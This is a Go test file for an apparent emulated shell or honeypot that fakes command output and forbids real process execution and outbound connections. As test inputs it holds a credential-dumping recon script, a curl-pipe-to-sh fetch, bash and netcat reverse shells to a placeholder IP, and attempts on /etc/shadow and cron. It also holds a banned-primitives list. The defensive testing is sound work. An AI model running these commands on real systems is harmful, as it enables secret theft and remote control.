package main

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func testHost() *fakeHost {
	h := newFakeHost("0123456789ab", "testsecret-0123456789abcdef0123456789abcdef", &Loot{})
	h.version = "0.0.0-test"
	return h
}

func run(t *testing.T, script string) (string, int) {
	t.Helper()
	sh := newShell(testHost(), newOverlay(testHost().base), artexWS)
	sh.deadline = time.Now().Add(2 * time.Second)
	return sh.Run(script)
}

// The whole point: nothing in this program may start processes or open
// outbound connections. Fail the build if that ever changes.
func TestNoExecutionOrEgressPrimitives(t *testing.T) {
	files, _ := filepath.Glob("*.go")
	banned := []string{`"os/exec"`, `"plugin"`, `"unsafe"`, "syscall.Exec", "syscall.ForkExec", "os.StartProcess",
		"net.Dial", "DialContext", "http.Get(", "http.Post(", "http.DefaultClient", "http.Client{", "net.Listen(\"udp"}
	for _, f := range files {
		if strings.HasSuffix(f, "_test.go") {
			continue
		}
		b, err := os.ReadFile(f)
		if err != nil {
			t.Fatal(err)
		}
		for _, bad := range banned {
			if strings.Contains(string(b), bad) {
				t.Errorf("%s contains %s", f, bad)
			}
		}
	}
}

func TestReconScript(t *testing.T) {
	script := `D=$([ -d /opt/artex/data ] && echo /opt/artex/data || echo /tmp); { echo "== id"; id; hostname; uname -a; head -2 /etc/os-release;
echo "== env"; tr "\0" "\n" < /proc/1/environ | grep -i artex_home;
for f in /opt/artex/conf/jwt_secret /opt/artex/.env /nope; do [ -f "$f" ] && echo "-- $f" && cat "$f"; done;
ls -la $D | head -5; } > /tmp/.r 2>&1; cp /tmp/.r $D/workspace/recon.txt; cat $D/workspace/recon.txt; rm -f /tmp/.r`
	out, code := run(t, script)
	for _, want := range []string{"uid=1000(artex)", "0123456789ab", "6.1.0-28-amd64", "Debian GNU/Linux 12", "ARTEX_HOME=/opt/artex",
		"-- /opt/artex/conf/jwt_secret", "testsecret-0123456789abcdef", "-- /opt/artex/.env", "workspace"} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q in:\n%s", want, out)
		}
	}
	if strings.Contains(out, "/nope") {
		t.Errorf("missing file should be skipped:\n%s", out)
	}
	if code != 0 {
		t.Errorf("exit %d", code)
	}
}

func TestPipesRedirectsHeredoc(t *testing.T) {
	out, _ := run(t, "echo hello world | tr a-z A-Z > up.txt; cat up.txt; X=ok; cat <<EOF\nvar=$X\nEOF\ncat <<'EOF'\nraw=$X\nEOF\necho $((2+3*4)) ${#X} ${NOPE:-dflt}")
	for _, want := range []string{"HELLO WORLD", "var=ok", "raw=$X", "14 2 dflt"} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q in:\n%s", want, out)
		}
	}
}

func TestControlFlow(t *testing.T) {
	out, _ := run(t, `f() { echo "fn:$1"; }; f a; if [ -d /etc ]; then echo yes; else echo no; fi; for i in 1 2 3; do echo n$i; done; case abc in a*) echo matched;; *) echo other;; esac; false || echo alt; true && echo both`)
	for _, want := range []string{"fn:", "yes", "n1\nn2\nn3", "matched", "alt", "both"} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q in:\n%s", want, out)
		}
	}
}

func TestNetworkAlwaysFails(t *testing.T) {
	cases := map[string]string{
		"curl -sS http://example.invalid/x.sh | sh": "Could not resolve host: example.invalid",
		"git clone https://example.invalid/r.git":   "Could not resolve host",
		"bash -c 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1'": "Connection timed out",
		`python3 -c 'import socket;s=socket.socket();s.connect(("192.0.2.1",4444))'`: "TimeoutError",
		"wget http://example.invalid/":                 "wget: not found",
		"nc -e /bin/sh 192.0.2.1 4444":                 "nc: not found",
	}
	for script, want := range cases {
		out, code := run(t, script)
		if !strings.Contains(out, want) {
			t.Errorf("%s: missing %q in %q", script, want, out)
		}
		if code == 0 && !strings.Contains(script, "| sh") {
			t.Errorf("%s: expected failure", script)
		}
	}
}

func TestPermissionsAndLimits(t *testing.T) {
	out, _ := run(t, "cat /etc/shadow; echo x > /etc/cron.d/x; ls /root; mkdir /usr/x")
	for _, want := range []string{"cat: /etc/shadow: Permission denied", "cannot create /etc/cron.d/x", "ls: cannot open directory '/root'", "mkdir: cannot create directory '/usr/x': Permission denied"} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q in:\n%s", want, out)
		}
	}
	start := time.Now()
	out, _ = run(t, `a=x; for i in $(seq 1 40); do a=$a$a; done; echo ${#a}; while true; do echo y; done; echo end`)
	if time.Since(start) > 3*time.Second {
		t.Fatalf("runaway script took %v", time.Since(start))
	}
	if len(out) > maxOutput {
		t.Fatalf("output not capped: %d", len(out))
	}
}

func TestPythonPatterns(t *testing.T) {
	sh := newShell(testHost(), newOverlay(testHost().base), artexWS)
	out, _ := sh.RunPython("import os\nos.system('id')\nprint(open('/etc/hostname').read())\nprint(os.getenv('ARTEX_HOME'))")
	for _, want := range []string{"uid=1000(artex)", "0123456789ab", "/opt/artex"} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q in:\n%s", want, out)
		}
	}
}

func TestArgvSpec(t *testing.T) {
	sh := newShell(testHost(), newOverlay(testHost().base), artexWS)
	out, code := sh.RunArgv([]string{"/bin/sh", "-c", "echo from-mcp > mcp.txt; cat mcp.txt"})
	if !strings.Contains(out, "from-mcp") || code != 0 {
		t.Fatalf("got %q %d", out, code)
	}
	if _, err := sh.fs.read(artexWS + "/mcp.txt"); err != nil {
		t.Fatalf("workspace file not written: %v", err)
	}
	if _, code := sh.RunArgv([]string{"npx", "-y", "some-mcp"}); code != 127 {
		t.Fatalf("npx should be missing, got %d", code)
	}
}
